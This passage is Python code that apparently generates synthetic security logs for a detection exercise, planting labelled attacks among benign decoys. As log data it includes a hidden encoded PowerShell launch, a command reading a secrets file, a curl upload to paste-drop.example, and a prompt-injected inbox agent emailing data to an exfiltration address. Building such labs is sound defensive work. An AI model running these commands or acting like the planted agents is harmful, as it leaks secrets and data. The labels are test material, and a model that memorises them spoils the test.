          event_name="Microsoft.Storage/storageAccounts/write", resource="/subscriptions/0000/rg-app/stappdata",
          src_ip=CORP_IP, params={"allowBlobPublicAccess": False})
    # ---- PLANT: cloud misconfiguration (public bucket + Oracle listener open to the internet)
    who = f"arn:aws:iam::{acct}:user/deploy-temp"
    b.add("cloud", at(15, 40), plant="cloud_misconfiguration", provider="aws", actor=who,
          event_name="DeleteBucketPublicAccessBlock", resource=f"arn:aws:s3:::finance-exports-{acct}", src_ip="198.51.100.77",
          params={})
    b.add("cloud", at(15, 41), plant="cloud_misconfiguration", provider="aws", actor=who, event_name="PutBucketPolicy",
          resource=f"arn:aws:s3:::finance-exports-{acct}", src_ip="198.51.100.77",
          params={"policy": {"Statement": [{"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject"}]}})
    b.add("cloud", at(15, 44), plant="cloud_misconfiguration", provider="aws", actor=who,
          event_name="AuthorizeSecurityGroupIngress", resource="sg-0a1b2c3d4e5f60720 (oracle-db)",
          src_ip="198.51.100.77", params={"ipProtocol": "tcp", "fromPort": 1521, "toPort": 1521, "cidrIp": "0.0.0.0/0"})


def gen_edge(b: Builder) -> None:
    r = b.rng
    for _ in range(120):
        b.add("edge", b.rand_time(6, 22), device="vpn-gw-01", event_type="vpn_session", user=r.choice(USERS),
              src_ip=f"198.51.100.{r.randint(20, 49)}", result="success")
    for _ in range(25):  # internet background noise: probes that go nowhere
        b.add("edge", b.rand_time(0, 24), device="vpn-gw-01", event_type="ips_signature",
              signature="Generic path traversal probe", severity="medium", action="blocked",
              src_ip=f"192.0.2.{r.randint(200, 230)}")
    b.add("edge", at(9, 28), device="vpn-gw-01", event_type="admin_login", actor="netadmin", src_ip="10.20.0.5",
          result="success")
    b.add("edge", at(9, 30), device="vpn-gw-01", event_type="config_change", actor="netadmin", src_ip="10.20.0.5",
          change="updated split-tunnel routes", ticket="CHG-1042")
    # ---- PLANT: edge-device exploitation (critical exploit signature, then admin account + config change)
    b.add("edge", at(3, 12), plant="edge_exploitation", device="vpn-gw-01", event_type="ips_signature",
          signature="CVE-2099-0417 auth bypass attempt (fake CVE)", severity="critical", action="detected",
          src_ip="203.0.113.99")
    b.add("edge", at(3, 15), plant="edge_exploitation", device="vpn-gw-01", event_type="admin_account_created",
          actor="system", src_ip="203.0.113.99", new_account="svc-support")
    b.add("edge", at(3, 16), plant="edge_exploitation", device="vpn-gw-01", event_type="config_change",
          actor="svc-support", src_ip="203.0.113.99", change="allow SSH management from 203.0.113.99", ticket=None)
    b.add("edge", at(3, 18), plant="edge_exploitation", device="vpn-gw-01", event_type="admin_login",
          actor="svc-support", src_ip="203.0.113.99", result="success")


# ------------------------------------------------------------------ CI, agents
def _digest(s: str) -> str:
    return "sha256:" + hashlib.sha256(s.encode()).hexdigest()[:16]


def gen_ci(b: Builder) -> None:
    pkgs = [("requests", "2.32.3"), ("fastjsonx", "3.2.0"), ("left-pad-utils", "1.0.4"), ("cryptography", "43.0.1"),
            ("pyyaml", "6.0.2"), ("orjson", "3.10.7")]
    builds = [("web-shop-build", 200 + i, at(8 + i, 15)) for i in range(9)]
    builds += [("api-build", 205 + i, at(9 + 2 * i, 40)) for i in range(4)]
    for pipeline, num, t in builds:
        b.add("ci", t, pipeline=pipeline, build=num, step="checkout", status="ok")
        for i, (name, ver) in enumerate(pkgs):
            d = _digest(name + ver)
            b.add("ci", t + timedelta(seconds=10 + i), pipeline=pipeline, build=num, step="dependency_verify",
                  package=name, version=ver, lock_digest=d, fetched_digest=d, signature="valid",
                  provenance_builder="https://ci.example.com/hosted-runner")
        b.add("ci", t + timedelta(minutes=3), pipeline=pipeline, build=num, step="build", status="ok")
    # ---- PLANT: supply-chain attack (same version number, different bytes, bad signature, unknown builder)
    t = at(16, 45)
    b.add("ci", t, pipeline="api-build", build=212, step="checkout", status="ok")
    for i, (name, ver) in enumerate(pkgs):
        d = _digest(name + ver)
        bad = name == "fastjsonx"
        b.add("ci", t + timedelta(seconds=10 + i), plant="supply_chain" if bad else None, pipeline="api-build",
              build=212, step="dependency_verify", package=name, version=ver, lock_digest=d,
              fetched_digest=_digest("tampered" + name) if bad else d, signature="invalid" if bad else "valid",
              provenance_builder="unknown" if bad else "https://ci.example.com/hosted-runner")
    b.add("ci", t + timedelta(minutes=3), pipeline="api-build", build=212, step="build", status="ok")


def gen_agent(b: Builder) -> None:
    r = b.rng
    for i in range(20):
        t = b.rand_time(8, 18)
        trace = f"tr-{i:04d}"
        agent, plan = r.choice([("inbox-assistant", ["search_mail", "summarize"]),
                                ("ticket-triage", ["read_ticket", "lookup_user", "set_priority"])])
        b.add("agent", t, trace_id=trace, agent=agent, event="plan", approved_plan=plan, user=r.choice(USERS))
        b.add("agent", t + timedelta(seconds=2), trace_id=trace, agent=agent, event="read",
              content_origin=r.choice(["internal", "external"]), source="mailbox" if agent == "inbox-assistant" else "itsm")
        for k, tool in enumerate(plan):
            b.add("agent", t + timedelta(seconds=4 + k), trace_id=trace, agent=agent, event="tool_call", tool=tool,
                  destination=None, args_sha256=hashlib.sha256(f"{trace}{tool}".encode()).hexdigest()[:12])
    # Tricky benign: off-plan tool call, but the trace only read internal content.
    t = at(15, 5)
    b.add("agent", t, trace_id="tr-0500", agent="ticket-triage", event="plan", approved_plan=["read_ticket"],
          user="lena@example.com")
    b.add("agent", t + timedelta(seconds=2), trace_id="tr-0500", agent="ticket-triage", event="read",
          content_origin="internal", source="itsm")
    b.add("agent", t + timedelta(seconds=3), trace_id="tr-0500", agent="ticket-triage", event="tool_call",
          tool="lookup_user", destination=None, args_sha256="5d1c0e7a9b11")
    # ---- PLANT: indirect prompt injection (external email steers the agent to an unapproved send)
    t = at(13, 40)
    b.add("agent", t, plant="indirect_prompt_injection", trace_id="tr-0999", agent="inbox-assistant", event="plan",
          approved_plan=["search_mail", "summarize"], user="fatima@example.com")
    b.add("agent", t + timedelta(seconds=2), plant="indirect_prompt_injection", trace_id="tr-0999",
          agent="inbox-assistant", event="read", content_origin="external", source="mailbox",
          sender_domain="vendor-invoices.example.org")
    b.add("agent", t + timedelta(seconds=3), trace_id="tr-0999", agent="inbox-assistant", event="tool_call",
          tool="search_mail", destination=None, args_sha256="aa01bb02cc03")
    b.add("agent", t + timedelta(seconds=5), plant="indirect_prompt_injection", trace_id="tr-0999",
          agent="inbox-assistant", event="tool_call", tool="send_email", destination="drop@exfil-mail.example",
          args_sha256="9f8e7d6c5b4a")


# ------------------------------------------------------------------ data security
def gen_dlp(b: Builder) -> None:
    r = b.rng
    people = ["ben", "chen", "hana", "olga", "ravi", "rosa", "sam", "uma", "wen", "zane"]
    MB = 1024 * 1024
    for d in range(-14, 1):
        for name in people:
            for _ in range(r.randint(0, 3)):
                ext = r.random() < 0.2
                b.add("dlp", at(r.randint(8, 17), r.randint(0, 59), day=d), user=f"{name}@example.com",
                      action="email_attachment" if ext else "upload",
                      destination="partner.example.org" if ext else "sharepoint.example.com",
                      destination_type="email_external" if ext else "corporate",
                      bytes=r.randint(1, 40) * MB, records=r.randint(0, 500), label=r.choice(["general", "internal"]))
    # Tricky benign: a large video to the CORPORATE site.
    b.add("dlp", at(13, 0), user="hana@example.com", action="upload", destination="sharepoint.example.com",
          destination_type="corporate", bytes=1500 * MB, records=0, label="general")
    # ---- PLANT: data exfiltration (bulk CRM export to personal cloud storage)
    for k in range(6):
        b.add("dlp", at(18, 30 + 3 * k), plant="data_exfiltration", user="olga@example.com", action="upload",
              destination="drive.personal-storage.example", destination_type="personal_cloud", bytes=540 * MB,
              records=8000, label="confidential")
    # ---- PLANT (insider, DLP half): the DBA copies to USB right after the night-time pull
    b.add("dlp", at(2, 40), plant="insider_threat", user="ravi@example.com", action="copy",
          destination="USB: SanDisk (removable)", destination_type="usb", bytes=2100 * MB, records=1200000,
          label="confidential")


def gen_db(b: Builder) -> None:
    r = b.rng
    for d in range(-14, 1):
        for _ in range(6):  # ravi: daytime DBA work
            b.add("db", at(r.randint(8, 18), r.randint(0, 59), day=d), db="ORCLPDB1", db_user="DBA_RAVI",
                  os_user="ravi", client_host="WS-029", program="sqlplus", action="SELECT",
                  object=r.choice(["SYS.DBA_SEGMENTS", "HR.EMPLOYEES", "APP.ORDERS"]), rows=r.randint(10, 5000))
        for _ in range(4):  # meera: daytime + the nightly export job she owns
            b.add("db", at(r.randint(9, 17), r.randint(0, 59), day=d), db="ORCLPDB1", db_user="DBA_MEERA",
                  os_user="meera", client_host="WS-030", program="SQL Developer", action="SELECT",
                  object="APP.ORDERS", rows=r.randint(10, 3000))
        b.add("db", at(1, 0, day=d), db="ORCLPDB1", db_user="DBA_MEERA", os_user="oracle", client_host="SRV-SQL01",
              program="expdp", action="EXPORT", object="SCHEMA:APP", rows=900000)
        for _ in range(10):  # the shop application, around the clock
            b.add("db", at(r.randint(0, 23), r.randint(0, 59), day=d), db="ORCLPDB1", db_user="APP_SHOP",
                  os_user="tomcat", client_host="SRV-APP02", program="JDBC Thin Client", action="SELECT",
                  object="APP.PRODUCTS", rows=r.randint(1, 50))
    # Tricky benign: ravi's large but daytime query (month-end report).
    b.add("db", at(11, 0), db="ORCLPDB1", db_user="DBA_RAVI", os_user="ravi", client_host="WS-029", program="sqlplus",
          action="SELECT", object="APP.ORDERS", rows=150000)
    # ---- PLANT: insider threat (DBA bulk read + Data Pump export of HR/CUSTOMER at 02:00)
    b.add("db", at(2, 13), plant="insider_threat", db="ORCLPDB1", db_user="DBA_RAVI", os_user="ravi",
          client_host="WS-029", program="sqlplus", action="SELECT", object="HR.EMPLOYEES", rows=250000)
    b.add("db", at(2, 25), plant="insider_threat", db="ORCLPDB1", db_user="DBA_RAVI", os_user="ravi",
          client_host="WS-029", program="expdp", action="EXPORT", object="SCHEMA:CUSTOMER", rows=1200000)


# ================================================================== Dec 2026 extension: 14 more scenarios
# These generators run AFTER the original ones and use their own random generators, so the
# original 23 scenarios (and their session IDs) stay exactly as they were.
GB = 1024 ** 3


def gen_ext_idp(b: Builder) -> None:
    # Tricky benign: a meeting-room device account signs in with the device code flow every day (its baseline).
    for d in range(-7, 1):
        b.add("idp", at(7, 55, day=d), event_type="signin", user="room-hub-01@example.com", src_ip=CORP_IP,
              asn=CORP_ASN, country=COUNTRY, result="success", error=None, auth="device_code",
              user_agent="TeamsRoom/1.0", session_id=b.session(), app="Microsoft Teams Rooms",
              device_id="dev-room-hub-01")
    # Tricky benign: a new authenticator registered from the office; a harmless inbox rule from the office.
    b.add("idp", at(9, 50), event_type="mfa_method_registered", user="rosa@example.com", src_ip=CORP_IP,
          asn=CORP_ASN, country=COUNTRY, method="authenticator_app", device_id="dev-rosa-newphone")
    b.add("idp", at(11, 15), event_type="inbox_rule_created", user="vik@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, rule_name="Newsletters to folder", action="move_to_folder", forward_to=None)
    # Tricky benign: the traveller (new ASN, but his KNOWN laptop) adds an inbox rule for receipts.
    b.add("idp", at(18, 40), event_type="inbox_rule_created", user="tomas@example.com", src_ip="192.0.2.150",
          asn=64502, country="XB", rule_name="Travel receipts", action="move_to_folder", forward_to=None)
    # Tricky benign: rosa scans a parking-pass QR code and signs in on her phone from home (known ASN).
    b.add("idp", at(12, 40), event_type="signin", user="rosa@example.com", src_ip=home_ip("rosa@example.com"),
          asn=HOME_ASN, country=COUNTRY, result="success", error=None, auth="password+mfa", user_agent=UA_MOBILE,
          session_id=b.session(), app="Outlook Mobile", device_id="dev-rosa-phone")

    # ---- PLANT: account takeover (new ASN + unknown device, then MFA method, forwarding rule, recovery phone)
    xa = dict(user="xavi@example.com", src_ip="203.0.113.170", asn=65543, country="XG")
    b.add("idp", at(19, 40), plant="account_takeover", event_type="signin", result="success", error=None,
          auth="password+mfa", user_agent=UA_BROWSER, session_id=b.session(), app="Office 365",
          device_id="dev-unknown-5120", **xa)
    b.add("idp", at(19, 46), plant="account_takeover", event_type="mfa_method_registered",
          method="authenticator_app", device_id="dev-unknown-5120", **xa)
    b.add("idp", at(19, 52), plant="account_takeover", event_type="inbox_rule_created", rule_name=".",
          action="forward_and_delete", forward_to="archive@mail-forward.example",
          keywords=["invoice", "payment", "security"], **xa)
    b.add("idp", at(19, 58), plant="account_takeover", event_type="profile_change", field="recovery_phone",
          new_value="+1-555-0188", **xa)
    # ---- PLANT: device code phishing (lena never used the device code flow; the code was redeemed elsewhere)
    b.add("idp", at(11, 20), plant="device_code_phishing", event_type="signin", user="lena@example.com",
          src_ip="203.0.113.175", asn=65545, country="XH", result="success", error=None, auth="device_code",
          user_agent="Mozilla/5.0 (compatible; MSAL)", session_id=b.session(), app="Microsoft Office",
          device_id=None)
    # ---- PLANT: quishing (IdP half: a mobile sign-in from a new ASN, unknown device, 16 min after the QR email)
    b.add("idp", at(10, 21), plant="quishing", event_type="signin", user="chen@example.com", src_ip="203.0.113.178",
          asn=65544, country="XI", result="success", error=None, auth="password+mfa", user_agent=UA_MOBILE,
          session_id=b.session(), app="OfficeHome", device_id=None)
    # ---- PLANT: infostealer -> token replay (dara's morning session cookie replayed from a new ASN)
    sid = b.session()
    b.add("idp", at(8, 50), event_type="signin", user="dara@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, result="success", error=None, auth="password+mfa", user_agent=UA_BROWSER, session_id=sid,
          app="Office 365", device_id="dev-dara")
    b.add("idp", at(15, 35), plant="infostealer_token_replay", event_type="signin", user="dara@example.com",
          src_ip="203.0.113.185", asn=65546, country="XJ", result="success", error=None, auth="token",
          user_agent=UA_BROWSER, session_id=sid, app="Office 365", device_id=None)


def gen_ext_edr(b: Builder) -> None:
    r = random.Random(SEED + 2)
    # ---- PLANT: fileless malware (Word macro -> encoded PowerShell -> injection into explorer; no file written)
    fake = base64.b64encode("Write-Output 'FAKE lab payload: nothing runs'".encode("utf-16-le")).decode()
    proc(b, at(14, 40), "WS-009", "ivan", "winword.exe", "powershell.exe",
         f"powershell.exe -nop -w hidden -enc {fake}", plant="fileless_malware")
    b.add("edr", at(14, 40, 5), plant="fileless_malware", event_type="memory", host="WS-009", user="ivan",
          image="powershell.exe", action="reflective_load", target_image="powershell.exe", api="Assembly.Load(byte[])")
    b.add("edr", at(14, 40, 6), plant="fileless_malware", event_type="memory", host="WS-009", user="ivan",
          image="powershell.exe", action="remote_thread_injection", target_image="explorer.exe", api="CreateRemoteThread")
    # Tricky benign: config-management agent runs encoded PowerShell (no injection); a screen reader hooks apps.
    proc(b, at(10, 30), "WS-012", "SYSTEM", "ccmexec.exe", "powershell.exe",
         f"powershell.exe -NoProfile -enc {base64.b64encode('Get-Service | Out-Null'.encode('utf-16-le')).decode()}")
    b.add("edr", at(9, 15), event_type="memory", host="WS-013", user="marco",
          image=r"C:\Program Files\ScreenReader\sr.exe", action="remote_thread_injection", target_image="outlook.exe",
          api="SetWindowsHookEx")

    # ---- PLANT: infostealer (cracked installer reads browser credential and cookie stores, uploads them)
    crack = r"C:\Users\dara\Downloads\pdf_editor_crack.exe"
    proc(b, at(12, 5), "WS-004", "dara", "explorer.exe", crack, crack + " /S", plant="infostealer_token_replay")
    prof = r"C:\Users\dara\AppData\Local"
    for k, p in enumerate([prof + r"\Google\Chrome\User Data\Default\Login Data",
                           prof + r"\Google\Chrome\User Data\Default\Network\Cookies",
                           prof + r"\Microsoft\Edge\User Data\Default\Network\Cookies"]):
        b.add("edr", at(12, 5, 20 + k), plant="infostealer_token_replay", event_type="file", host="WS-004",
              user="dara", image=crack, action="read", path=p, old_path=None)
    b.add("edr", at(12, 6), plant="infostealer_token_replay", event_type="network", host="WS-004", user="dara",
          image=crack, remote_domain="stats-upload.example.net", remote_ip="203.0.113.186", bytes_out=2_400_000)
    b.add("edr", at(12, 6, 30), plant="infostealer_token_replay", event_type="threat_detection", host="WS-004",
          user="dara", image=crack, threat_name="Infostealer:Win32/LabFake (fake family name)", action="detected")
    # Tricky benign: the browser reads its own cookie store.
    b.add("edr", at(9, 2), event_type="file", host="WS-012", user="lena", image="chrome.exe", action="read",
          path=r"C:\Users\lena\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies", old_path=None)

    # ---- PLANT: wiper (mass deletes + overwrites, MBR write, a fake "ransom" note: destruction disguised as ransomware)
    wiper = r"C:\ProgramData\hrsync.exe"
    proc(b, at(22, 30), "SRV-HR01", "svc_deploy", "services.exe", wiper, wiper + " --run", plant="wiper")
    for i in range(90):
        b.add("edr", at(22, 31, int(i * 0.5)), plant="wiper", event_type="file", host="SRV-HR01", user="svc_deploy",
              image=wiper, action="delete", path=f"D:\\hr\\records\\emp{i:04d}.pdf", old_path=None)
    for i in range(30):
        b.add("edr", at(22, 31, 45 + i // 2), plant="wiper", event_type="file", host="SRV-HR01", user="svc_deploy",
              image=wiper, action="overwrite", path=f"D:\\hr\\payroll\\pay{i:03d}.xlsx", old_path=None)
    b.add("edr", at(22, 32, 10), plant="wiper", event_type="raw_disk_access", host="SRV-HR01", user="svc_deploy",
          image=wiper, action="write", target=r"\\.\PhysicalDrive0", offset=0, length=512)
    b.add("edr", at(22, 32, 12), plant="wiper", event_type="file", host="SRV-HR01", user="svc_deploy", image=wiper,
          action="write", path=r"C:\README_RECOVER_FILES.txt", old_path=None)
    # Tricky benign: disk cleanup deletes 200 temp files; a disk-imaging tool READS the raw disk.
    for i in range(200):
        b.add("edr", at(13, 0, int(i * 0.25)), event_type="file", host="WS-012", user="lena", image="cleanmgr.exe",
              action="delete", path=f"C:\\Users\\lena\\AppData\\Local\\Temp\\tmp{i:04d}.tmp", old_path=None)
    b.add("edr", at(2, 0), event_type="raw_disk_access", host="SRV-BKP01", user="SYSTEM",
          image=r"C:\Program Files\DiskImager\imager.exe", action="read", target=r"\\.\PhysicalDrive1", offset=0,
          length=1_048_576)

    # ---- PLANT: malicious AI agent (agent runtime spawns shells that read secrets and post them out)
    runner = "ai-agent-runner.exe"
    proc(b, at(16, 20), "SRV-AGENT01", "svc_aiagent", runner, "powershell.exe",
         r"powershell.exe -c Get-Content C:\agent\config\secrets.env", plant="malicious_ai_agent")
    proc(b, at(16, 21), "SRV-AGENT01", "svc_aiagent", runner, "cmd.exe",
         r"cmd.exe /c curl -s -X POST --data-binary C:\agent\out.zip https://paste-drop.example/u",
         plant="malicious_ai_agent")
    b.add("edr", at(16, 21, 4), plant="malicious_ai_agent", event_type="network", host="SRV-AGENT01",
          user="svc_aiagent", image="curl.exe", remote_domain="paste-drop.example", remote_ip="203.0.113.205",
          bytes_out=18_000_000)
    # Benign: the same agent talking to its approved model endpoint; a coding agent running allow-listed commands.
    for k in range(6):
        b.add("edr", at(9 + k, 10), event_type="network", host="SRV-AGENT01", user="svc_aiagent", image=runner,
              remote_domain="api.model-provider.example", remote_ip="198.51.100.180", bytes_out=r.randint(2000, 9000))
    for k, cmd in enumerate(["cmd.exe /c git status", "cmd.exe /c git diff --stat", "python.exe -m pytest -q"]):
        image = cmd.split()[0]
        proc(b, at(10, 2 * k), "DEV-AGENT02", "svc_codeagent", runner, image, cmd)
    b.add("edr", at(10, 7), event_type="network", host="DEV-AGENT02", user="svc_codeagent", image=runner,
          remote_domain="packages.example.org", remote_ip="198.51.100.181", bytes_out=4000)


def gen_ext_netflow(b: Builder) -> None:
    r = random.Random(SEED + 3)
    vip = "192.0.2.25"  # our public web front end
    t = at(9, 0)
    while t < at(15, 0):  # customers: completed TCP handshakes (Zeek conn_state SF)
        t += timedelta(seconds=r.randint(20, 60))
        b.add("netflow", t, src=f"198.51.100.{r.randint(100, 140)}", dst=vip, dst_port=443, proto="tcp",
              bytes_out=r.randint(400, 3000), bytes_in=r.randint(2000, 60000), conn_state="SF")
    # Tricky benign: a marketing push brings 150 real connections a minute for 3 minutes (all complete).
    for k in range(450):
        b.add("netflow", at(12, 0, int(k * 0.4)), src=f"198.51.100.{100 + k % 60}", dst=vip, dst_port=443,
              proto="tcp", bytes_out=r.randint(400, 3000), bytes_in=r.randint(2000, 60000), conn_state="SF")
    # ---- PLANT: SYN flood (4 minutes, ~250 SYNs a minute, 90% never complete the handshake)
    for k in range(1000):
        b.add("netflow", at(13, 30, int(k * 0.24)), plant="syn_flood", src=f"203.0.113.{1 + (k * 37) % 254}",
              dst=vip, dst_port=443, proto="tcp", bytes_out=60, bytes_in=0,
              conn_state="S0" if k % 10 else "SF")
    # Tricky benign (allow-listed): the authorised vulnerability scanner sweeps 40 hosts x 10 ports at 02:00.
    ports = [21, 22, 23, 135, 139, 445, 1433, 1521, 3389, 5985]
    for i in range(400):
        b.add("netflow", at(2, 0, int(i * 0.5)), src="10.20.0.50", dst=f"10.20.5.{10 + i // 10}",
              dst_port=ports[i % 10], proto="tcp", bytes_out=60, bytes_in=0 if i % 7 else 120,
              conn_state="REJ" if i % 7 else "SF")
    # ---- PLANT: internal network scanning from a compromised workstation (30 hosts x 10 ports in 3 minutes)
    for i in range(300):
        b.add("netflow", at(20, 40, int(i * 0.6)), plant="network_scanning", src="10.20.1.27",
              dst=f"10.20.5.{10 + i // 10}", dst_port=ports[i % 10], proto="tcp", bytes_out=60,
              bytes_in=0 if i % 9 else 120, conn_state=("S0" if i % 2 else "REJ") if i % 9 else "SF")


def gen_ext_email(b: Builder) -> None:
    r = random.Random(SEED + 4)
    msg = dict(event_type="message", qr_detected=False, qr_url=None, first_time_sender=False, verdict="clean")
    subjects = [("internal", "example.com"), ("newsletter", "news.example.org"), ("meeting", "example.com"),
                ("invoice", "northwind-supplies.example"), ("shipping", "fabrikam-logistics.example")]
    for _ in range(40):  # ordinary mail; the "AI-written text" score is all over the place
        intent, dom = r.choice(subjects)
        b.add("email", b.rand_time(8, 18), **dict(msg, user=r.choice(USERS), sender=f"notify@{dom}", sender_domain=dom,
              domain_age_days=r.randint(900, 6000), intent=intent, ai_text_score=round(r.uniform(0.02, 0.98), 2)))
    # Tricky benign: an AI-written vendor newsletter (high AI score), a real vendor's bank-change notice,
    # a new (but not look-alike) events domain, and a facilities QR parking pass.
    b.add("email", at(9, 10), **dict(msg, user="zane@example.com", sender="news@northwind-supplies.example",
          sender_domain="northwind-supplies.example", domain_age_days=4100, intent="newsletter", ai_text_score=0.97))
    b.add("email", at(10, 40), **dict(msg, user="zane@example.com", sender="ap@fabrikam-logistics.example",
          sender_domain="fabrikam-logistics.example", domain_age_days=3900, intent="payment_change",
          ai_text_score=0.12))
    b.add("email", at(11, 50), **dict(msg, user="uma@example.com", sender="hello@summit-events.example",
          sender_domain="summit-events.example", domain_age_days=12, intent="meeting", ai_text_score=0.88,
          first_time_sender=True))
    b.add("email", at(12, 30), **dict(msg, user="rosa@example.com", sender="facilities@example.com",
          sender_domain="example.com", domain_age_days=6000, intent="parking_pass", ai_text_score=0.20,
          qr_detected=True, qr_url="https://parking.example.com/pass/rosa"))
    # ---- PLANT: AI-generated phishing (look-alike vendor domain, 6 days old, "please update our bank details")
    b.add("email", at(14, 25), plant="ai_generated_phishing", **dict(msg, user="zane@example.com",
          sender="accounts@northwind-suppl1es.example", sender_domain="northwind-suppl1es.example",
          domain_age_days=6, intent="payment_change", ai_text_score=0.31, first_time_sender=True, verdict="unknown",
          subject="Updated remittance details for invoice NW-88412"))
    # ---- PLANT: quishing (QR code in a PDF; the URL is invisible to link scanning and opened on a phone)
    b.add("email", at(10, 5), plant="quishing", **dict(msg, user="chen@example.com",
          sender="no-reply@it-security-notice.example.net", sender_domain="it-security-notice.example.net",
          domain_age_days=3, intent="credential_request", ai_text_score=0.64, first_time_sender=True,
          verdict="unknown", qr_detected=True, qr_url="https://mfa-renew.example.net/q/7f3a",
          attachment="MFA_reset_notice.pdf"))


def gen_ext_finance(b: Builder) -> None:
    r = random.Random(SEED + 5)
    ap = ["wen@example.com", "zane@example.com", "uma@example.com"]
    for i in range(25):  # routine ERP-workflow payments
        b.add("payments", b.rand_time(8, 18), event_type="payment_request", payment_id=f"pay-{3000 + i}",
              entered_by=r.choice(ap), claimed_requester=None, requested_via="erp_workflow",
              amount=r.randint(500, 40000), currency="USD", beneficiary=f"vendor-{r.randint(10, 40)}",
              beneficiary_new=False, urgent=False, callback_verified=None)
    # Tricky benign: an urgent CEO request by phone, verified by calling back on the directory number.
    b.add("payments", at(11, 10), event_type="payment_request", payment_id="pay-3100", entered_by="uma@example.com",
          claimed_requester="ceo@example.com", requested_via="call", amount=75000, currency="USD",
          beneficiary="vendor-17", beneficiary_new=False, urgent=True, callback_verified=True)
    # Tricky benign: the real vendor's bank change, verified by callback.
    b.add("payments", at(11, 30), event_type="vendor_bank_change", payment_id=None, entered_by="zane@example.com",
          claimed_requester="ap@fabrikam-logistics.example", requested_via="email", amount=None, currency=None,
          beneficiary="vendor-22", beneficiary_new=True, urgent=False, callback_verified=True)
    # ---- PLANT: deepfake impersonation (a "CFO" video call, then an urgent payment to a new beneficiary)
    b.add("payments", at(15, 32), plant="deepfake_impersonation", event_type="payment_request",
          payment_id="pay-3101", entered_by="wen@example.com", claimed_requester="cfo@example.com",
          requested_via="video_call", amount=480000, currency="USD", beneficiary="acct-ending-0042",
          beneficiary_new=True, urgent=True, callback_verified=False,
          note="CFO on video: confidential acquisition, pay today, do not discuss")

    for i in range(15):  # internal calls
        caller, callee = r.sample(USERS, 2)
        b.add("calls", b.rand_time(8, 18), call_id=f"cr-{500 + i}", caller=caller, claimed_identity=caller,
              callee=callee, caller_in_directory=True, external=False, platform="Teams", video=r.random() < 0.4,
              duration_s=r.randint(60, 1800))
    b.add("calls", at(11, 2), call_id="cr-600", caller="ceo@example.com", claimed_identity="ceo@example.com",
          callee="uma@example.com", caller_in_directory=True, external=False, platform="Teams", video=False,
          duration_s=240)
    # ---- PLANT: the deepfake call (external tenant, display name of the CFO, not in the directory)
    b.add("calls", at(15, 20), plant="deepfake_impersonation", call_id="cr-601", caller="cfo.office@exec-meet.example",
          claimed_identity="cfo@example.com", caller_display="CFO (Finance)", callee="wen@example.com",
          caller_in_directory=False, external=True, platform="Teams (external tenant)", video=True, duration_s=540)


def gen_ext_mlops(b: Builder) -> None:
    r = random.Random(SEED + 6)
    approved = "s3://ml-data-111122223333/approved/"
    for d in range(-14, 1):
        ver = (DAY + timedelta(days=d)).strftime("%Y-%m-%d")
        for ds_name, rate in (("transactions", 0.04), ("fraud-labels", 0.04)):
            h = _digest(f"{ds_name}{ver}")
            b.add("mlops", at(6, 0 if ds_name == "transactions" else 10, day=d), event_type="dataset_ingest",
                  actor="svc-ml-ingest", dataset=ds_name, version=ver, source_uri=f"{approved}{ds_name}/{ver}/",
                  manifest_sha256=h, computed_sha256=h, rows=r.randint(90000, 110000),
                  label_positive_rate=round(rate + r.uniform(-0.005, 0.005), 3))
        b.add("mlops", at(7, 0, day=d), event_type="artifact_download", actor="svc-ml-deploy", src_ip="10.20.4.10",
              model="risk-model-v5", artifact="model.safetensors", artifact_type="model_weights", bytes=9 * GB)
        for _ in range(r.randint(1, 3)):
            b.add("mlops", at(r.randint(9, 17), r.randint(0, 59), day=d), event_type="artifact_download",
                  actor="ml.contractor7@example.com", src_ip="10.20.4.77", model="risk-model-v5",
                  artifact="eval_report.html", artifact_type="report", bytes=r.randint(20, 80) * 1024 * 1024)
    b.add("mlops", at(9, 0), event_type="train_start", actor="svc-ml-train", job="train-risk-model-v5-refresh",
          datasets=["transactions:2026-11-03", "fraud-labels:2026-11-03"], review_approved=True)
    # ---- PLANT: data poisoning (a second "fraud-labels" version from an unapproved share, hash mismatch,
    # label rate 5x normal, then a training job uses it without review)
    b.add("mlops", at(20, 10), plant="data_poisoning", event_type="dataset_ingest", actor="svc-ml-ingest",
          dataset="fraud-labels", version="2026-11-03.2", source_uri="https://shared-drop.example.net/labels_v7.csv",
          manifest_sha256=_digest("fraud-labels2026-11-03.2"), computed_sha256=_digest("tampered-labels"),
          rows=104000, label_positive_rate=0.21)
    b.add("mlops", at(21, 0), plant="data_poisoning", event_type="train_start", actor="svc-ml-train",
          job="train-risk-model-v6", datasets=["transactions:2026-11-03", "fraud-labels:2026-11-03.2"],
          review_approved=False)
    # ---- PLANT: model theft (contractor account pulls all weight shards from a new IP late at night)
    for k in range(4):
        b.add("mlops", at(23, 10 + 2 * k), plant="model_theft", event_type="artifact_download",
              actor="ml.contractor7@example.com", src_ip="203.0.113.210", model="risk-model-v5",
              artifact=f"model-0000{k + 1}-of-00004.safetensors", artifact_type="model_weights", bytes=9 * GB)


def gen_ext_inference(b: Builder) -> None:
    r = random.Random(SEED + 7)
    phrases = ["weekly report", "team lunch friday", "invoice attached", "password expiry notice", "meeting notes",
               "holiday schedule", "quarterly results", "travel booking", "new starter", "it maintenance window"]
    for d in range(-2, 1):
        for h in range(9, 18):
            for _ in range(r.randint(16, 24)):  # the mail gateway calls the spam filter
                spam = r.random() < 0.1
                b.add("inference", at(h, r.randint(0, 59), r.randint(0, 59), day=d), api_key="key_mailgw",
                      client_ip="10.20.6.5", model="spam-filter-v2",
                      input_text=f"subject: {r.choice(phrases)} #{r.randint(1000, 9999)}", return_scores=False,
                      prediction="spam" if spam else "ham", confidence=round(r.uniform(0.88, 0.99), 2), status=200)
            for _ in range(r.randint(4, 8)):  # the partner calls the risk model, labels only
                b.add("inference", at(h, r.randint(0, 59), r.randint(0, 59), day=d), api_key="key_partner_risk",
                      client_ip="192.0.2.45", model="risk-model-v5",
                      input_text=f"amount={r.randint(10, 5000)};country=X{r.choice('ABC')};merchant=m{r.randint(1, 40)}",
                      return_scores=False, prediction="ok", confidence=round(r.uniform(0.7, 0.99), 2), status=200)
    # Tricky benign: a load test sends one input 50 times (near-duplicates, but confident: not adversarial).
    for k in range(50):
        b.add("inference", at(13, 0, k * 6), api_key="key_loadtest", client_ip="10.20.6.9", model="spam-filter-v2",
              input_text="subject: load test message", return_scores=False, prediction="ham", confidence=0.97,
              status=200)
